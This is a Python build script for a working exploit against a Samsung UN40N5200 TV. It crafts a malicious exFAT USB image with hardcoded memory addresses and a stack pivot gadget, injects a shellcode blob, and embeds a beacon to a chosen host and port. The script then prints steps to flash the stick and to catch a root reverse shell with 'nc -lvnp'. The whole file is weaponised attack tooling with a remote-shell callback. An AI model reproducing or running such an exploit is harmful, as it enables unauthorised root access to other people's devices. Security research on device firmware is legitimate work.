#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-only
"""Build the complete 80 MiB two-partition USB image for UN40N5200 (T-KTSNAKUC-1350.7).

Layout: MBR; p1 exFAT trigger @ LBA 2048 (8 MiB); p2 empty FAT32 proof @ LBA 18432 (64 MiB).
Tested on UN40N5200AFXZA, 18_KANTS_FHD, T-KTSNAKUC-1350.7, Linux 4.1.10.
"""
import argparse
import gzip
import math
import os
import shutil
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
DEST = 0xBE879AA0
STORE_FRAME = 0xBE879AF0
FAKE_SP = 0xBE879F80
SCRATCH = 0xBE879E00
SAVE_IP = 0xBE879DC0
FULL = 0xBE879B38
LDM_IP = 0xC049E2BC
INJECT_OFF = 1428


def run(cmd):
    print("+", " ".join(str(c) for c in cmd))
    subprocess.run(cmd, check=True)


def verify_p1(p1, cave, num_ext, n_entries):
    img = open(p1, "rb").read()
    cave_blob = open(cave, "rb").read()
    bs = img[:512]
    fat_off = struct.unpack_from("<I", bs, 80)[0] * 512
    heap_off = struct.unpack_from("<I", bs, 88)[0] * 512
    root_clu = struct.unpack_from("<I", bs, 96)[0]
    bps = 1 << bs[108]
    spc = 1 << bs[109]

    def clu_off(c):
        return heap_off + (c - 2) * spc * bps

    def next_clu(c):
        return struct.unpack_from("<I", img, fat_off + c * 4)[0]

    chain, c = [], root_clu
    while 2 <= c < 0xFFFFFFF8 and len(chain) < 200:
        chain.append(c)
        c = next_clu(c)
    data = b"".join(img[clu_off(c):clu_off(c) + spc * bps] for c in chain)
    for idx in range(0, len(data) - 64, 32):
        if (data[idx] == 0x85 and data[idx + 1] == num_ext
                and data[idx + 32] == 0xC0 and data[idx + 64] == 0xC1):
            start = idx + 64
            stream = b"".join(data[start + 32 * k + 2:start + 32 * k + 32]
                              for k in range(n_entries))
            for off in (528, 548, 552, 556):
                print(f"  stream[{off}:{off+4}] = {stream[off:off+4].hex()}")
            if stream[INJECT_OFF:INJECT_OFF + len(cave_blob)] != cave_blob:
                raise SystemExit("trigger stream blob mismatch")
            print("  trigger stream + cave blob verified")
            return
    raise SystemExit("crafted exFAT entry set not found in p1")


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--host", required=True, help="PC IP/hostname the TV connects back to")
    ap.add_argument("--port", type=int, default=4444,
                    help="base port; shell connects to port+1 (default 4445)")
    ap.add_argument("--out-dir", default="out")
    ap.add_argument("--out", help="output USB image (default OUT_DIR/usb.img)")
    ap.add_argument("--p2", help="optional existing 64 MiB FAT32 p2 image")
    ap.add_argument("--force", action="store_true", help="overwrite existing outputs")
    a = ap.parse_args()

    out_dir = os.path.abspath(a.out_dir)
    os.makedirs(out_dir, exist_ok=True)
    out = os.path.abspath(a.out) if a.out else os.path.join(out_dir, "usb.img")
    work = os.path.join(out_dir, "build")
    os.makedirs(work, exist_ok=True)

    def ensure_new(path):
        if os.path.exists(path) and not a.force:
            raise SystemExit(f"{path} exists; pass --force to overwrite")

    stage = os.path.join(work, "stage.bin")
    cave = os.path.join(work, "cave.bin")
    p1 = os.path.join(work, "p1.img")
    ensure_new(stage)
    ensure_new(cave)
    ensure_new(p1)
    ensure_new(out)

    run([sys.executable, os.path.join(HERE, "build_stage_boot.py"),
         "--beacon", f"{a.host}:{a.port}", "--out", stage,
         "--keep-asm", os.path.join(work, "stage.S")])
    run([sys.executable, os.path.join(HERE, "build_cave_blob_mod.py"),
         "--payload", stage, "--out", cave])

    blob_len = os.path.getsize(cave)
    num_ext = math.ceil((INJECT_OFF + blob_len) / 30) + 1
    n_entries = num_ext - 1
    run([sys.executable, os.path.join(HERE, "mk_trigger.py"), p1,
         "--size-mb", "8", "--num-ext", str(num_ext), "--entries", str(n_entries),
         "--pattern", "ascii",
         "--put", f"528:{DEST:08x}",
         "--put", f"548:{STORE_FRAME:08x}",
         "--put", f"552:{FAKE_SP:08x}",
         "--put", f"556:{LDM_IP:08x}",
         "--inject-allow-zero", f"{INJECT_OFF}:{cave}"])
    print(f"num_ext={num_ext} entries={n_entries} cave={blob_len} bytes")
    verify_p1(p1, cave, num_ext, n_entries)

    if a.p2:
        p2 = os.path.abspath(a.p2)
        if not os.path.isfile(p2):
            raise SystemExit(f"p2 not found: {p2}")
    else:
        p2 = os.path.join(work, "p2.img")
        if not os.path.exists(p2):
            run([sys.executable, os.path.join(HERE, "make_proof_volume.py"), p2])
        else:
            print("reusing", p2)

    run([sys.executable, os.path.join(HERE, "build_usb_kant.py"),
         "--p1", p1, "--p2", p2, "--out", out])
    gz = os.path.join(work, "p1.img.gz")
    with open(p1, "rb") as fi, gzip.open(gz, "wb", compresslevel=9) as fo:
        shutil.copyfileobj(fi, fo)

    print("\nBuilt:", out)
    print(f"Flash with: dd if={out} of=/dev/sdX bs=4M conv=fsync status=progress")
    print(f"Listen on port {a.port+1}, e.g.: nc -lvnp {a.port+1}")
    print("Insert the stick into the TV and cold boot; do not touch /opt/media while root.")


if __name__ == "__main__":
    main()
